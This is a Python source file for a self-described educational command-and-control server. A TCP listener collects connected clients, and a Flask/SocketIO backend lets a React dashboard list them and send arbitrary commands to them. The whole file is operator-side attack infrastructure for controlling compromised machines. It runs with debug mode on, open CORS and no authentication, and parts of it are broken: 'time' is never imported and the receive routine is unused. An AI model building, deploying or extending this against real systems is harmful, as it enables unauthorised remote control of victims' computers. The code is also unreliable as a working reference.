#!/usr/bin/env python3
"""
Custom C2 Server with React Dashboard
Author: Bushra Fatima
"""

import socket
import threading
import json
import base64
import os
from datetime import datetime
from flask import Flask
from flask_socketio import SocketIO
import eventlet
eventlet.monkey_patch()

# Flask and WebSocket setup
app = Flask(__name__)
socketio = SocketIO(app, cors_allowed_origins="*")

# Global C2 server instance
c2_server_instance = None

@app.route('/')
def index():
    return "C2 Server Backend - React Dashboard Connects Here"

# WebSocket events for React dashboard
@socketio.on('connect')
def handle_connect():
    print('📊 React Dashboard Connected')
    if c2_server_instance:
        # Send current clients to dashboard
        clients_data = []
        for client_id, info in c2_server_instance.clients.items():
            clients_data.append({
                'id': client_id,
                'ip': info['address'][0],
                'port': info['address'][1],
                'connected_at': info['connected_at'],
                'status': 'connected'
            })
        socketio.emit('clients_update', clients_data)

@socketio.on('send_command')
def handle_send_command(data):
    """Receive commands from React dashboard and send to clients"""
    client_id = data.get('client_id')
    command = data.get('command')
    
    if c2_server_instance and client_id in c2_server_instance.clients:
        # Send command to the client
        cmd_msg = {
            'type': 'command',
            'command': command,
            'timestamp': datetime.now().isoformat()
        }
        c2_server_instance.send_json(
            c2_server_instance.clients[client_id]['socket'], 
            cmd_msg
        )
        print(f"📡 Command sent via dashboard: {command} to {client_id}")

class C2Server:
    def __init__(self, host='0.0.0.0', port=8080):  # CHANGED PORT
        self.host = host
        self.port = port
        self.clients = {}
        self.running = True
        
        # Create server socket
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
    def start_server(self):
        """Start the C2 server and listen for connections"""
        try:
            self.server.bind((self.host, self.port))
            self.server.listen(5)
            print(f"[+] C2 Server started on {self.host}:{self.port}")
            print("[+] Waiting for client connections...")
            
            # Start accepting connections
            self.accept_connections()
            
        except Exception as e:
            print(f"[-] Failed to start server: {e}")
            
    def accept_connections(self):
        """Accept incoming client connections"""
        while self.running:
            try:
                client_socket, client_address = self.server.accept()
                print(f"[+] New connection from {client_address[0]}:{client_address[1]}")
                
                # Handle client in separate thread
                client_thread = threading.Thread(
                    target=self.handle_client,
                    args=(client_socket, client_address)
                )
                client_thread.daemon = True
                client_thread.start()
                
            except Exception as e:
                if self.running:
                    print(f"[-] Connection error: {e}")
    
    def handle_client(self, client_socket, client_address):
        """Handle communication with a connected client"""
        client_id = f"{client_address[0]}:{client_address[1]}"
        self.clients[client_id] = {
            'socket': client_socket,
            'address': client_address,
            'connected_at': datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        
        # Notify React dashboard about new client
        client_data = {
            'id': client_id,
            'ip': client_address[0],
            'port': client_address[1],
            'connected_at': self.clients[client_id]['connected_at'],
            'status': 'connected'
        }
        socketio.emit('client_connected', client_data)
        
        try:
            # Send welcome message
            welcome_msg = {
                'type': 'system',
                'message': 'Connected to C2 Server',
                'timestamp': datetime.now().isoformat()
            }
            self.send_json(client_socket, welcome_msg)
            
            # Main command loop
            while self.running:
                # For now, we'll handle commands via WebSocket only
                # You can keep terminal commands or remove them
                time.sleep(1)
                        
        except Exception as e:
            print(f"[-] Client {client_id} disconnected: {e}")
        finally:
            client_socket.close()
            if client_id in self.clients:
                del self.clients[client_id]
            print(f"[-] Client {client_id} removed")
            socketio.emit('client_disconnected', {'client_id': client_id})
    
    def send_json(self, sock, data):
        """Send JSON data over socket"""
        try:
            json_data = json.dumps(data).encode('utf-8')
            sock.send(len(json_data).to_bytes(4, byteorder='big'))
            sock.send(json_data)
        except Exception as e:
            print(f"[-] Send error: {e}")
    
    def receive_json(self, sock):
        """Receive JSON data from socket"""
        try:
            length_data = sock.recv(4)
            if not length_data:
                return None
                
            data_length = int.from_bytes(length_data, byteorder='big')
            
            chunks = []
            bytes_received = 0
            while bytes_received < data_length:
                chunk = sock.recv(min(4096, data_length - bytes_received))
                if not chunk:
                    return None
                chunks.append(chunk)
                bytes_received += len(chunk)
                
            json_data = b''.join(chunks).decode('utf-8')
            return json.loads(json_data)
            
        except Exception as e:
            print(f"[-] Receive error: {e}")
            return None

def main():
    """Main function to start the C2 server"""
    print("""
    ╔══════════════════════════════════════════════╗
    ║           CUSTOM C2 SERVER + DASHBOARD       ║
    ║           Educational Purpose Only           ║
    ╚══════════════════════════════════════════════╝
    """)
    
    global c2_server_instance
    c2_server_instance = C2Server(port=8080)
    
    # Start C2 server in background thread
    server_thread = threading.Thread(target=c2_server_instance.start_server)
    server_thread.daemon = True
    server_thread.start()
    
    print("[+] C2 Server running on port 8080")
    print("[+] WebSocket Dashboard available")
    print("[+] React frontend should connect to this server")
    
    # Start Flask + WebSocket server
    socketio.run(app, host='0.0.0.0', port=5000, debug=True)

if __name__ == "__main__":
    main()